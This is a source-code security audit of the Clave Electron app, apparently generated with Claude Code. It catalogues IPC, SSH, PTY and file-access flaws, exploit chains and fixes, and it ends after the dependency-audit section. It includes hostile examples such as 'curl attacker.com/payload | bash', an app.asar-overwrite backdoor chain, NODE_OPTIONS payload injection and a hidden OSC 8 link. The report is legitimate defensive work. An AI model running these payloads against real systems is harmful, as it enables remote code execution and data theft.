# Clave Security Audit

**Audit Date:** May 2-3, 2026
**Clave Version:** Electron 39.5.2, electron-builder 26.0.12
**Audit Scope:** Source code analysis only (no runtime/dynamic analysis)
**Auditor:** Automated security analysis via Claude Code
**Platform:** macOS (primary target)

---

## TL;DR

Clave is **conditionally safe** to run. The application has no malware, no data exfiltration, and no hidden network activity -- but it has significant security design gaps inherited from its Electron architecture. The most critical finding is that all 24 privilege-critical IPC handlers (process spawn, SSH exec, arbitrary file read/write, OS URL handlers) accept renderer-controlled input with zero validation, meaning any XSS vulnerability would escalate to full system compromise. The most important positive finding is that Clave correctly uses `contextIsolation: true` with `nodeIntegration: false`, and its plugin system is entirely read-only with no code execution surface. Clave is safe to use if you understand the IPC trust model and do not open untrusted `.clave` workspace files.

---

## Audit Methodology

This audit examined the complete Clave source code across a 6-phase approach:

1. **Foundation (Phase 1):** Established the security baseline by documenting the `sandbox: false` configuration and enumerating all 104 IPC channels across 18 handler files, tiered by privilege level (T1/T2/T3).
2. **Critical RCE Vectors (Phase 2):** Traced every T1 (critical) IPC handler end-to-end from renderer call site through preload to the main-process privileged operation, documenting injection and code execution paths.
3. **Data Exposure and Network (Phase 3):** Audited outbound network connections (OpenClaw WebSocket, auto-updater), credential storage (safeStorage, plaintext tokens), and CSP/XSS attack surface.
4. **Defense-in-Depth (Phase 4):** Assessed npm dependency supply chain (943 packages, `npm audit`) and lifecycle script security (preinstall/postinstall hooks).
5. **Build Pipeline (Phase 5):** Inspected Electron fuse configuration, macOS entitlements, code signing, and build script integrity.
6. **Differentiators (Phase 6):** Audited terminal escape sequence injection, plugin trust model, and session data privacy.

**Severity framework:** Findings affecting the renderer-to-main process boundary use a 1.5x severity multiplier because Clave operates with `sandbox: false` + `nodeIntegration: false` + `contextIsolation: true`, making the preload/contextBridge the sole isolation boundary. This multiplier was established in Phase 1 and applied consistently across all subsequent findings.

**What was tested:** Every IPC channel, every file handler, every network connection, every credential storage mechanism, every build configuration, and every data capture mechanism in the source code.

**What was NOT tested:** Runtime behavior, binary inspection of built artifacts, network traffic analysis, fuzzing, or penetration testing against a running instance.

---

## Verdict

**CONDITIONAL -- Safe to use with awareness of the following conditions:**

1. **Do not open untrusted `.clave` workspace files.** Malicious `.clave` files in cloned repositories can define terminal commands with `commandMode: 'auto'` that auto-execute when the workspace toolbar button is clicked, and can enable `dangerousMode` which runs Claude Code without permission checks. There is no workspace trust model analogous to VS Code's Workspace Trust feature. (RCE-03)

2. **Do not use Clave on untrusted networks for OpenClaw remote connections.** The OpenClaw WebSocket client connects exclusively over plaintext `ws://` (no TLS), transmitting the authentication token in cleartext JSON. Any network observer can intercept the token and gain `operator.admin` access to the OpenClaw gateway. (NET-01)

3. **Understand that any future XSS vulnerability would be catastrophic.** The combination of `sandbox: false`, zero IPC input validation (0 of 18 handler files validate sender identity), and 24 T1-critical channels means a single XSS exploit would grant arbitrary local process execution, remote SSH command execution, and full filesystem read/write. Currently, no exploitable XSS path exists -- shiki HTML escaping is correct and react-markdown does not render raw HTML -- but the defense margin is thin. (Phase 1 Sandbox Analysis, NET-04)

4. **Update simple-git to >= 3.32.3.** Two command injection CVEs (CVE-2026-28292 CRITICAL CVSS 9.8, CVE-2026-28291 HIGH CVSS 8.1) compound with the zero-validation git IPC handlers to create a concrete renderer-to-command-execution chain. (SCH-01)

**What makes Clave safe despite these conditions:** Clave has no malware indicators, no hidden network connections, no data exfiltration channels, clean lifecycle scripts (zero preinstall scripts across 943 packages), proper code signing with Apple notarization (36+ successful releases), and the application's core design correctly uses `contextIsolation: true` with `nodeIntegration: false`. The identified issues are design-level gaps in defense-in-depth, not intentional malicious behavior.

---

## Findings Summary Table

### CRITICAL

| ID | Title | CVSS | Component | Description |
|----|-------|------|-----------|-------------|
| RCE-01 | shell.openExternal exploit chain | 8.6-9.1 | `shell-handlers.ts:5`, 5 renderer call sites | Zero URL scheme validation on `shell:openExternal`; click-free `autoLaunchLocalhost` variant via `.clave` files; inconsistency with guarded `setWindowOpenHandler` |
| RCE-02a | ssh:exec arbitrary remote command execution | -- | `ssh-handlers.ts:19`, `ssh-manager.ts:94` | Renderer-controlled command string passed directly to SSH2 `client.exec()` with zero validation |
| RCE-02b | cd ${cwd} shell command injection | -- | `ssh-manager.ts:143` | String interpolation `cd ${cwd}\n` enables shell injection via semicolons, `$()`, or backticks |
| RCE-03a | pty:spawn + initialCommand injection | -- | `pty-manager.ts:183-190`, 11 renderer call sites | Renderer-controlled `initialCommand` written to PTY stdin with optional `autoExecute: true`; zero validation |
| RCE-03b | dangerousMode flag abuse | -- | `pty-manager.ts:145-146` | Boolean flag spawns Claude Code with `--dangerously-skip-permissions`, disabling all tool-call confirmations |
| RCE-03c | .clave supply-chain attack | -- | `clave-file-handlers.ts:85-111`, `ToolbarTerminalPopover.tsx:67-70` | Workspace files in repositories auto-execute terminal commands on toolbar button click; no workspace trust model |
| RCE-04a | clave:read-image universal file exfiltration | -- | `clave-file-handlers.ts:5-21` | Reads any file as binary, returns full content as base64; despite name, not restricted to images |
| RCE-04b | clave:write-file arbitrary file write | -- | `clave-file-handlers.ts:147-215` | Writes JSON-formatted content to any filesystem path with zero validation |
| RCE-04c | clave:read-file arbitrary JSON file read | -- | `clave-file-handlers.ts:116-143` | Reads any file; JSON.parse constraint limits content return but functions as file existence oracle |
| SCH-03a | ASAR integrity + clave:write-file compound | -- | `electron-builder.yml` (no `electronFuses`), `clave-file-handlers.ts` | Renderer-triggered persistent code injection: IPC file write to app.asar + no ASAR integrity validation = persistent backdoor on next launch |

### HIGH

| ID | Title | CVSS | Component | Description |
|----|-------|------|-----------|-------------|
| RCE-02c | privateKeyPath arbitrary local file read (LATENT) | -- | `ssh-manager.ts:59`, `location-manager.ts:99` | `readFileSync(config.privateKeyPath)` code path exists but `getCredentials()` currently omits the field; one-line activation distance |
| RCE-02d | ssh:shell-write ongoing command injection | -- | `ssh-handlers.ts:38-41` | Arbitrary data written to any active SSH shell stdin; no ownership verification |
| RCE-03d | pty:write keystroke injection | -- | `pty-handlers.ts:49-70`, `pty-manager.ts:196-198` | Arbitrary data written to any active PTY session; session IDs obtainable via `pty:list` |
| RCE-04d | validatePath() bypass via rootCwd | -- | `file-manager.ts:31-37` | `rootCwd` comes from renderer; setting `rootCwd='/'` makes `startsWith('/')` check always pass |
| RCE-04e | app:save-avatar file copy exfiltration | -- | `app-handlers.ts:158-169` | Copies any readable file to predictable userData location; two-step exfiltration with clave:read-image |
| NET-01 | OpenClaw ws:// plaintext transport | 9.0 | `openclaw-client.ts:48`, `agent-handlers.ts:29` | Hardcoded `ws://` scheme; auth token transmitted in cleartext JSON; zero message schema validation; infinite reconnect resends token |
| NET-02a | Plaintext OpenClaw token in locations.json | 8.4 | `location-manager.ts:130` | Authentication credential (operator.admin scope) stored without encryption alongside encrypted SSH passwords |
| SCH-01 | simple-git@3.31.1 compound with git IPC handlers | 9.8 (CVE) | `git-manager.ts`, `git-handlers.ts` | 2 CVEs (CVE-2026-28292, CVE-2026-28291) + zero-validation git IPC handlers = renderer-to-command-execution chain |
| SCH-03b | OnlyLoadAppFromAsar fuse disabled | -- | `electron-builder.yml` | Electron loads from app/ directory if app.asar absent/corrupt; enables directory-based code injection |
| DIF-01a | OSC 8 hyperlink + shell:openExternal compound | -- | `use-terminal.ts:71-75`, `shell-handlers.ts:5-7` | Terminal output injection via OSC 8 escape sequences feeds directly into zero-validation openExternal; high-trust delivery channel |

### MEDIUM

| ID | Title | CVSS | Component | Description |
|----|-------|------|-----------|-------------|
| NET-04 | CSP gaps: blob: in script-src, missing object-src/base-uri | -- | `src/renderer/index.html:6-9` | `blob:` enables script escalation; missing directives weaken defense-in-depth; no current XSS but catastrophic consequence if one appears |
| SCH-03c | RunAsNode fuse enabled (default) | -- | `electron-builder.yml` | `ELECTRON_RUN_AS_NODE=1` repurposes signed binary as Node.js runtime inheriting TCC permissions |
| SCH-03d | NODE_OPTIONS fuse enabled (default) | -- | `electron-builder.yml` | `NODE_OPTIONS="--require /tmp/payload.js"` injects code at startup |
| SCH-03e | Inspector fuse enabled (default) | -- | `electron-builder.yml` | `--inspect=9229` opens debug port; `SIGUSR1` activates on running process |
| SCH-04 | allow-dyld-environment-variables entitlement (unnecessary) | -- | `build/entitlements.mac.plist` | Enables `DYLD_INSERT_LIBRARIES` code injection; not required for Electron operation |
| DIF-01b | Terminal output zero-filtering data path | -- | `pty-handlers.ts:17-20`, `use-terminal.ts:166-167` | Raw PTY output reaches xterm.js with zero filtering at all 3 stages; enables visual deception via CSI sequences |
| DIF-03a | Session summarizer sends truncated content to Anthropic API | -- | `session-summarizer.ts` | Up to 80 messages (800 chars each) sent via `claude -p`; user toggle exists; anti-injection measures present |
| DIF-03b | Title generation without user opt-out | -- | `title-generator.ts` | First user message sent to Anthropic API without truncation; no separate toggle; consent gap |
| NET-02b | privateKeyPath stored in locations.json | -- | `location-manager.ts` | Reveals SSH key file location; combined with clave:read-image creates exfiltration path |

### LOW

| ID | Title | CVSS | Component | Description |
|----|-------|------|-----------|-------------|
| NET-03 | Auto-updater limited downgrade protection | -- | `auto-updater.ts` | Client-side version comparison depends on HTTPS integrity; no explicit minimum version pinning |
| SCH-02 | Lifecycle scripts supply chain (clean) | -- | 8/943 packages | All legitimate; zero preinstall scripts; 3 production scripts have no network access |
| NET-02c | safeStorage SSH passwords (positive, low residual risk) | -- | `location-manager.ts:49-53` | Correctly encrypted via macOS Keychain; fail-closed on decryption failure; no encryption availability check |
| DIF-01c | Bidirectional device report feedback loop | -- | `use-terminal.ts:126-128` | DA1/DA2 responses hardcoded; DSR numeric-only; DECRQSS partial/broken; low exploitability |
| DIF-03c | No encryption at rest for session data | -- | `journal-manager.ts`, `usage-manager.ts` | Standard macOS user-directory permissions; relies on OS-level FileVault |
| SCH-03f | Cookie encryption fuse disabled | -- | `electron-builder.yml` | Plaintext cookie store; low impact as Clave does not use cookies for authentication |

### INFORMATIONAL

| ID | Title | Component | Description |
|----|-------|-----------|-------------|
| DIF-02 | Plugin system is read-only (positive finding) | `src/main/inventory/` | All 8 scanners confirmed as read-only metadata operations; zero code execution surface; JSON.parse only |
| Phase 1 | IPC surface: 104 channels, 0/18 handler files validate sender | `src/main/ipc-handlers/` | 24 T1-critical, 52 T2-high, 28 T3-low; only `app:set-icon` has effective allowlist validation |

---

## Compound Chain Analysis

Individual findings are concerning, but certain combinations create attack scenarios significantly worse than either finding alone. These three compound chains represent the highest-priority risks in Clave.

### Chain 1: ASAR + clave:write-file -- Persistent Code Injection (CRITICAL)

**Findings involved:** SCH-03 (Electron fuses disabled) + RCE-04 (unrestricted file write)

**Chain:**
1. Attacker achieves XSS in the renderer (or a compromised renderer component calls IPC directly)
2. XSS calls `window.electronAPI.writeFile('/', '/Applications/Clave.app/Contents/Resources/app.asar', maliciousContent)` via `fs:write-file` with the `validatePath()` rootCwd='/' bypass
3. The ASAR archive is overwritten with attacker-controlled content
4. Because `EnableEmbeddedAsarIntegrityValidation` is DISABLED (default), Electron does not verify the archive integrity on next launch
5. Injected code executes in the main process with full Node.js privileges on every subsequent app launch

**Why the combination is worse:** RCE-04 alone provides one-time file write capability. SCH-03 alone means the binary accepts tampered archives. Combined, a single XSS event creates a **persistent backdoor** that survives app restarts and system reboots with no detection mechanism. The attack escalates from renderer-context IPC calls to permanent main-process code execution.

**Compound severity:** CRITICAL

### Chain 2: simple-git CVEs + git IPC handlers -- Renderer to Command Execution (HIGH-CRITICAL)

**Findings involved:** SCH-01 (simple-git@3.31.1 CVEs) + Phase 2 IPC findings (zero-validation git handlers)

**Chain:**
1. Phase 2 documented that git IPC handlers (`git:commit-diff`, `git:commit-files`, `git:check-ignored`, `git:stage`, `git:discard`) pass renderer-controlled arguments directly to `git.raw()` with zero validation
2. simple-git@3.31.1 has CVE-2026-28292 (CVSS 9.8, blockUnsafeOperationsPlugin bypass) and CVE-2026-28291 (CVSS 8.1, option-parsing bypass)
3. A compromised renderer supplies arguments like `['-c', 'protocol.allow=always', '--', 'dummy']` via `git:check-ignored`'s renderer-controlled `paths` array
4. Pre-3.32.0 simple-git's incomplete option filtering allows these to reach the git CLI
5. The `-c` flag overrides security-critical git configuration, enabling arbitrary protocol handlers and command execution

**Why the combination is worse:** Without the CVEs, the zero-validation IPC handlers are a latent risk -- simple-git's built-in filtering might catch obvious injection attempts. With the CVEs, the filtering is proven bypassable, converting a design gap into a known exploitable vulnerability. The fix requires both updating simple-git AND adding IPC-boundary validation.

**Compound severity:** HIGH-CRITICAL

### Chain 3: Terminal injection + shell:openExternal -- High-Trust Link Delivery (HIGH)

**Findings involved:** DIF-01 (terminal escape sequence injection) + RCE-01 (unvalidated openExternal)

**Chain:**
1. A PTY process (or compromised remote SSH host) outputs an OSC 8 hyperlink escape sequence: `\x1b]8;;calc://evil\x07Click for docs\x1b]8;;\x07`
2. The raw escape sequence traverses the zero-filtering data path (main -> IPC -> renderer -> terminal.write())
3. xterm.js renders "Click for docs" as a clickable hyperlink with the hidden URL
4. User clicks the terminal link (high implicit trust -- terminal output looks like normal CLI output)
5. `linkHandler.activate` fires, calling `window.electronAPI.openExternal('calc://evil')` with zero URL scheme validation
6. macOS invokes the arbitrary protocol handler

**Why the combination is worse:** RCE-01 alone requires the attacker to get a malicious URL into the renderer context. DIF-01 provides the delivery mechanism -- terminal output is where Clave users spend most of their time, and OSC 8's separate URL/display-text fields enable social engineering where benign-looking link text hides a dangerous URL. The terminal is a higher-trust delivery channel than web content.

**Compound severity:** HIGH

### Additional Compound Chains

- **XSS -> all 104 IPC channels:** Any future XSS vulnerability (currently theoretical due to correct shiki escaping) would immediately grant access to all 104 IPC channels including 24 T1-critical channels, due to `sandbox: false` and zero sender verification. The CSP `blob:` in `script-src` ensures any limited injection escalates to full script execution.
- **Credential theft via file exfiltration + plaintext storage:** `clave:read-image` (any file as base64) + plaintext `openclawToken` in `locations.json` (NET-02) = single IPC call extracts the admin token for every configured OpenClaw gateway.
- **Plaintext ws:// transport + stolen token replay:** NET-01 (ws:// only) + NET-02 (plaintext token at rest) = attacker who captures one network packet gains permanent admin access (no token rotation, infinite reconnect resends same token).

---

## Positive Findings

The audit identified several areas where Clave implements security correctly. These positive findings provide important context for the overall verdict.

1. **safeStorage for SSH passwords (NET-02):** SSH passwords are encrypted via Electron's `safeStorage` API backed by macOS Keychain. The encryption occurs immediately before disk write (`safeStorage.encryptString()` at `location-manager.ts:51`), decryption is on-demand with plaintext held in memory only for connection duration, and decryption failures are fail-closed (connection fails rather than exposing credentials).

2. **Auto-updater with proper signing (NET-03):** `autoDownload: false` requires explicit user-initiated download. HTTPS transport via GitHub Releases with no HTTP fallback. Dual-layer verification: SHA-512 hash from `latest-mac.yml` AND macOS code signing via Squirrel.Mac. Not affected by CVE-2024-39698 (Windows-only, version post-fix). The renderer cannot influence which binary gets installed.

3. **Plugin system is read-only (DIF-02):** All 8 inventory scanners (`scanPlugins`, `scanSkills`, `scanCommands`, `scanHooks`, `scanMcp`, `scanAgents`, `scanClaudeMd`, `scanMemory`) perform exclusively read-only metadata operations. No `require()`, no `import()`, no `exec()`, no `eval()`. Plugin code execution is entirely Claude Code's responsibility. `JSON.parse()` is the only parsing operation applied to plugin data.

4. **Clean lifecycle scripts (SCH-02):** Zero preinstall scripts across all 943 packages. Only 8 packages (0.85%) have any lifecycle scripts, and all 8 are legitimate: native addon compilation (node-pty, ssh2, cpu-features, fsevents), official binary downloads (electron, esbuild), and platform detection (electron-winstaller). No production dependency downloads external resources during install.

5. **contextIsolation: true (Phase 1):** Electron's context isolation is active (default since Electron 12, not overridden). The renderer's JavaScript context is isolated from the preload's context, preventing prototype pollution attacks from renderer to preload.

6. **nodeIntegration: false (Phase 1):** The renderer cannot call `require()` or access Node.js APIs directly. All main-process access goes through the typed `window.electronAPI` surface defined via `contextBridge.exposeInMainWorld()`.

7. **setWindowOpenHandler guarded (RCE-01):** The `setWindowOpenHandler` at `src/main/index.ts:71-79` correctly implements an `http/https` URL scheme allowlist -- demonstrating the developer's awareness of the `shell.openExternal` risk. The gap is that this protection was not applied to the IPC handler.

8. **Code signing and notarization operational (SCH-04):** Credentials excluded from source control (`.env` in `.gitignore` + `electron-builder.yml` file exclusions). `notarize: true` enables Apple notarization. Hardened runtime defaults to `true` (enforced by Apple's notarization requirement). 36+ successful releases confirm the pipeline works.

9. **react-markdown without rehype-raw (NET-04):** The `rehype-raw` plugin is NOT installed, meaning react-markdown does NOT render raw HTML in Markdown content. Raw HTML tags are escaped to text. This is a significant XSS defense for the Markdown rendering path.

---

## Remediation Priorities

### Quick Wins (Config-Only Changes)

| # | Remediation | Effort | Risk Reduced | Finding |
|---|------------|--------|-------------|---------|
| 1 | Enable Electron fuses via `electronFuses` block in `electron-builder.yml` | Trivial | Blocks ASAR tampering (CRITICAL compound), RunAsNode, NODE_OPTIONS, inspector LOTL attacks | SCH-03 |
| 2 | Remove `allow-dyld-environment-variables` from `build/entitlements.mac.plist` | Trivial | Blocks DYLD_INSERT_LIBRARIES code injection against signed binary | SCH-04 |
| 3 | Add `object-src 'none'`, `base-uri 'self'`, `form-action 'self'` to CSP meta tag | Trivial | Closes defense-in-depth gaps in CSP | NET-04 |
| 4 | Remove `blob:` from `script-src` in CSP (verify no feature requires it first) | Trivial | Prevents script escalation via blob URLs if XSS is ever achieved | NET-04 |
| 5 | Encrypt OpenClaw token via `safeStorage` (same pattern as SSH passwords) | Moderate | Eliminates plaintext credential at rest; blocks credential theft via file read | NET-02 |
| 6 | Strip `openclawToken` from `location:list` IPC response | Moderate | Prevents unnecessary credential exposure to renderer context on every list call | NET-02 |

### Architectural Changes (Code Modifications)

| # | Remediation | Effort | Risk Reduced | Finding |
|---|------------|--------|-------------|---------|
| 7 | Add URL scheme allowlist to `shell:openExternal` IPC handler (match existing `setWindowOpenHandler` pattern) | Moderate | Blocks arbitrary OS protocol handler invocation from renderer; breaks terminal injection compound chain | RCE-01, DIF-01 |
| 8 | Validate/sanitize `ssh:exec` commands (allowlist or user confirmation dialog) | Significant | Blocks arbitrary remote command execution from renderer | RCE-02 |
| 9 | Shell-escape `cd ${cwd}` parameter (single-quote wrapping) | Moderate | Blocks shell injection via SSH open-shell CWD parameter | RCE-02 |
| 10 | Add input validation to `pty:spawn` `initialCommand` (user confirmation for external sources) | Moderate | Blocks command injection via `.clave` file terminal commands | RCE-03 |
| 11 | Implement path validation for `clave:read-file`, `clave:write-file`, `clave:read-image` (server-side workspace allowlist) | Moderate | Blocks unrestricted filesystem access from renderer | RCE-04 |
| 12 | Add sender verification to IPC handlers (`event.senderFrame.url` or `event.sender` allowlist) | Significant | Adds defense-in-depth layer for all 104 IPC channels | Phase 1 |
| 13 | Implement `.clave` file trust model (analogous to VS Code Workspace Trust) | Significant | Blocks supply-chain attacks via workspace files in cloned repositories | RCE-03 |
| 14 | Update simple-git to >= 3.32.3 AND add IPC-boundary input validation for git handlers | Moderate | Closes 2 CVEs and adds validation for renderer-controlled git arguments | SCH-01 |

---

## Finding Details

### Phase 1: Foundation -- Sandbox and IPC Surface

#### Sandbox Disabled (Severity Baseline)

**Severity:** Establishes 1.5x multiplier for all renderer-side findings
**Component:** `src/main/index.ts:34-37`
**CVSS:** N/A (baseline configuration, not standalone vulnerability)

Clave explicitly sets `sandbox: false` in `webPreferences`, overriding Electron's default of `sandbox: true` (enforced since Electron 20, August 2022). Combined with the defaults `nodeIntegration: false` and `contextIsolation: true`, this creates a configuration where:

- The preload script has full, unrestricted Node.js access
- The renderer is limited to the contextBridge API (`window.electronAPI`)
- The contextBridge is the ONE AND ONLY isolation boundary
- XSS in the renderer grants access to all 104 IPC channels, including 24 T1-critical channels

This configuration deviates from Electron's security recommendations and is the root cause of the elevated severity across all renderer-side findings.

**Evidence:** `src/main/index.ts:36` -- `sandbox: false`
**Source document:** `.planning/phases/01-foundation-sandbox-ipc-surface/01-SANDBOX-ANALYSIS.md`

#### IPC Channel Inventory (104 Channels, Zero Sender Validation)

**Severity:** INFORMATIONAL (inventory, not standalone vulnerability)
**Component:** `src/preload/index.ts` (289 lines), 18 handler files in `src/main/ipc-handlers/`

The complete IPC surface comprises 104 renderer-to-main channels (100 invoke + 4 send) and 20 main-to-renderer push patterns. Channel distribution: 24 T1-critical (process spawn, remote exec, arbitrary filesystem), 52 T2-high (data read, config modification), 28 T3-low (UI state, read-only info).

Zero out of 18 handler files validate sender identity. The `event` parameter is either named `_event` (explicitly unused) or used only for `BrowserWindow.fromWebContents(event.sender)` for dialog positioning. Only 1 of 24 T1 channels (`app:set-icon`) has effective input validation (allowlist of 3 values).

**Evidence:** `src/preload/index.ts:16-287` (all channel definitions), `src/main/ipc-handlers/` (18 handler files)
**Source document:** `.planning/phases/01-foundation-sandbox-ipc-surface/01-IPC-INVENTORY.md`

---

### Phase 2: Critical RCE Vectors

#### RCE-01: shell.openExternal Exploit Chain

**Severity:** CRITICAL (1.5x multiplier applied)
**CVSS:** 8.6-9.1
**Component:** `src/main/ipc-handlers/shell-handlers.ts:5-7`, `src/preload/index.ts:71`

The `shell:openExternal` IPC handler passes renderer-controlled URL strings directly to Electron's `shell.openExternal()` with zero URL scheme validation, enabling invocation of arbitrary OS protocol handlers. Five distinct renderer call sites feed unvalidated URLs into this handler, including one click-free auto-launch path triggered by `.clave` file configuration (`autoLaunchLocalhost: true` at `session-store.ts:582-589`).

The developer demonstrably understood the risk -- `setWindowOpenHandler` at `src/main/index.ts:71-79` implements exactly the `http/https` allowlist that the IPC handler lacks. CVE precedents: CVE-2020-25019 (Jitsi Meet), CVE-2020-16608 (multiple Electron apps).

**Exploit scenario:** XSS payload calls `window.electronAPI.openExternal('file:///Applications/Calculator.app')`, bypassing xterm.js link detection entirely. The call goes directly through the preload to the unvalidated handler.

**Source document:** `.planning/phases/02-critical-rce-vectors/02-FINDING-RCE-01-shell-openExternal.md`

#### RCE-02: SSH Command Injection (4 Vectors)

**Severity:** CRITICAL overall (individual vectors: ssh:exec CRITICAL, cd ${cwd} CRITICAL, privateKeyPath HIGH, ssh:shell-write HIGH)
**Component:** `src/main/ssh-manager.ts`, `src/main/ipc-handlers/ssh-handlers.ts`

Four distinct SSH-related injection vectors enable a compromised renderer to execute arbitrary commands on remote servers:

- **ssh:exec (CRITICAL):** Renderer-controlled command string passed directly to SSH2's `client.exec()` at `ssh-manager.ts:94` with zero validation. A single IPC call can execute `curl attacker.com/payload | bash` on any SSH-connected server.
- **cd ${cwd} (CRITICAL):** String interpolation at `ssh-manager.ts:143` (`channel.write(\`cd ${cwd}\n\`)`) enables shell injection via semicolons, `$()`, or backticks. Three distinct payload types documented.
- **privateKeyPath (HIGH, LATENT):** `readFileSync(config.privateKeyPath)` at `ssh-manager.ts:59` would read any file if `getCredentials()` were fixed to include the field. Currently dead code due to omission at `location-manager.ts:99-104`. The field IS stored in `locations.json` via the renderer.
- **ssh:shell-write (HIGH):** Arbitrary data written to any active SSH shell stdin via `ssh-handlers.ts:38-41`. No shell ID ownership verification. Fire-and-forget (`ipcMain.on`, not `handle`).

**Source document:** `.planning/phases/02-critical-rce-vectors/02-FINDING-RCE-02-ssh-injection.md`

#### RCE-03: PTY Spawn Chain and .clave Supply-Chain Attack

**Severity:** CRITICAL overall (initialCommand CRITICAL, dangerousMode CRITICAL, .clave CRITICAL, pty:write HIGH)
**Component:** `src/main/pty-manager.ts`, `src/main/ipc-handlers/pty-handlers.ts`, `src/main/ipc-handlers/clave-file-handlers.ts`

The PTY system enables arbitrary local code execution through four vectors:

- **initialCommand injection (CRITICAL):** Renderer-controlled `initialCommand` string written directly to PTY stdin at `pty-manager.ts:188` with optional `autoExecute: true` (appends `\r` for Enter). 11 renderer call sites, zero validation at any layer.
- **dangerousMode (CRITICAL):** Boolean flag adds `--dangerously-skip-permissions` to Claude CLI args at `pty-manager.ts:145-146`. Combined with `pty:write`, enables unrestricted AI-assisted code execution. Settable via `.clave` files.
- **.clave supply-chain attack (CRITICAL):** Malicious workspace files in cloned repositories define terminal commands with `commandMode: 'auto'` that auto-execute when the toolbar button is clicked (`ToolbarTerminalPopover.tsx:67-70`). Requires 2 user interactions (add workspace + click button). No workspace trust model.
- **pty:write keystroke injection (HIGH):** Arbitrary data written to any active PTY session via `pty-manager.ts:196-198`. Session IDs obtainable from `pty:list`. No ownership verification.

**Source document:** `.planning/phases/02-critical-rce-vectors/02-FINDING-RCE-03-pty-spawn.md`

#### RCE-04: File Handler Unrestricted Filesystem Access

**Severity:** CRITICAL overall
**Component:** `src/main/ipc-handlers/clave-file-handlers.ts`, `src/main/file-manager.ts`, `src/main/ipc-handlers/app-handlers.ts`

Twelve file handler channels provide a complete filesystem exploitation toolkit:

- **clave:read-image (CRITICAL):** Reads any file as binary, returns full content as base64 (`clave-file-handlers.ts:5-21`). The `application/octet-stream` fallback MIME type means any file extension works. This is the single most powerful data exfiltration channel.
- **clave:write-file (CRITICAL):** Writes JSON-formatted content to any path (`clave-file-handlers.ts:147-215`). No path restriction, no user confirmation.
- **clave:read-file (HIGH):** Reads any file as UTF-8; `JSON.parse()` constraint limits content exfiltration to JSON files but provides file existence oracle.
- **validatePath() bypass (HIGH):** `file-manager.ts:31-37` checks `startsWith(rootCwd)` but `rootCwd` comes from the renderer. Setting `rootCwd='/'` makes the check always pass for `fs:write-file`, `fs:create-file`, `fs:create-directory`.
- **app:save-avatar (HIGH):** Copies any readable file to predictable `userData/avatars/` location (`app-handlers.ts:158-169`). Enables two-step exfiltration with `clave:read-image`.

The only effective path validation in the codebase is `assertInsideProjectsRoot()` in `claude-history-handlers.ts`, which uses a hardcoded server-side root (`~/.claude/projects/`).

**Source document:** `.planning/phases/02-critical-rce-vectors/02-FINDING-RCE-04-file-handlers.md`

#### T1 Coverage Matrix

All 24 T1 (critical) IPC channels were traced end-to-end across 4 primary finding documents and 4 supplementary traces. 20 of 24 T1 channels (83%) have no effective validation. Only `app:set-icon` (1 of 24, 4%) has an effective allowlist.

**Source document:** `.planning/phases/02-critical-rce-vectors/02-T1-COVERAGE-MATRIX.md`

---

### Phase 3: Data Exposure and Network

#### NET-01: OpenClaw WebSocket Plaintext Transport

**Severity:** HIGH (1.5x multiplier applied)
**CVSS:** 9.0
**Component:** `src/main/openclaw-client.ts`, `src/main/ipc-handlers/agent-handlers.ts:29`

The OpenClaw WebSocket client connects exclusively over plaintext `ws://` -- no `wss://` option exists in the codebase. The URL is constructed as a hardcoded `ws://` template literal at `agent-handlers.ts:29`. During the connection handshake, the auth token is transmitted in a JSON body (`{ auth: { token } }`) over this unencrypted channel. The client requests `['operator.admin']` scope (highest privilege level).

The exponential backoff reconnection loop (1s to 30s max) resends the same token on every reconnect attempt with no rotation, amplifying the interception window. Received messages undergo zero schema validation -- only `JSON.parse()` with type assertions.

**Source document:** `.planning/phases/03-data-exposure-network/03-FINDING-NET-01-openclaw-websocket.md`

#### NET-02: Credential Storage Gap

**Severity:** HIGH (1.5x for plaintext token), LOW (safeStorage SSH passwords)
**CVSS:** 8.4 (plaintext token)
**Component:** `src/main/location-manager.ts`

SSH passwords are properly encrypted via `safeStorage` (backed by macOS Keychain) and stored in a separate `locations-credentials.json` file. However, the OpenClaw authentication token (`openclawToken`) is stored as plaintext in `locations.json` alongside non-sensitive metadata, creating a false sense of comprehensive credential protection. The `location:list` IPC handler returns the plaintext token to the renderer on every call.

The token lifecycle reveals the irony: initially extracted over SSH (encrypted transport), then stored as plaintext, then transmitted over `ws://` (plaintext transport).

**Source document:** `.planning/phases/03-data-exposure-network/03-FINDING-NET-02-credential-storage.md`

#### NET-03: Auto-Updater Integrity

**Severity:** LOW
**Component:** `src/main/auto-updater.ts`, `electron-builder.yml`

The auto-updater is well-designed. Not affected by CVE-2024-39698 (Windows-only, Clave version 6.7.3 post-fix). Key protections: `autoDownload: false` (user-initiated download only), HTTPS transport via GitHub Releases, dual-layer verification (SHA-512 + macOS code signing), and the renderer cannot influence which binary is installed. Limited downgrade protection via client-side version comparison is the only gap.

**Source document:** `.planning/phases/03-data-exposure-network/03-FINDING-NET-03-auto-updater.md`

#### NET-04: CSP Completeness and XSS Chain Viability

**Severity:** MEDIUM (1.5x multiplier applied)
**Component:** `src/renderer/index.html:6-9`, `src/renderer/src/hooks/use-syntax-highlight.ts`

CSP gaps: `blob:` in `script-src` enables script escalation if any injection is achieved; missing `object-src`, `base-uri`, and `form-action` directives. All 3 `dangerouslySetInnerHTML` sites consume HTML from shiki's `codeToHtml()` which correctly HTML-escapes content. No current exploitable XSS path exists. The `react-markdown` component does NOT install `rehype-raw`, so raw HTML in Markdown is not rendered.

The MEDIUM rating reflects: CSP gaps are real defense-in-depth weaknesses, but no active XSS exists. The consequence of any future XSS would be catastrophic (all 104 IPC channels accessible).

**Source document:** `.planning/phases/03-data-exposure-network/03-FINDING-NET-04-csp-xss.md`

---

### Phase 4: Defense-in-Depth

#### SCH-01: npm Dependency Audit -- simple-git CRITICAL

**Severity:** HIGH-CRITICAL (compound with Phase 2)
**CVSS:** 9.8 (CVE-2026-28292), 8.1 (CVE-2026-28291)
**Component:** `src/main/git-manager.ts`, `src/main/ipc-handlers/git-handlers.ts`

simple-git@3.31.1 has two unpatched command injection CVEs that compound with the zero-validation git IPC handlers. The renderer controls all arguments to `git.raw()` calls in git-manager.ts (via `git:commit-diff`, `git:commit-files`, `git:check-ignored`, `git:stage`, `git:discard`). Fix version: 3.32.3.

The 18 Electron@39.5.2 CVEs were individually assessed -- ALL are NOT EXPLOITABLE or LOW in Clave's architecture (no VideoFrame, no offscreen, hardcoded webPreferences). picomatch@2.3.1 rated LOW (hardcoded glob patterns, renderer cannot control pattern). All 10 dev-only vulnerabilities confirmed as NONE impact on shipped app.

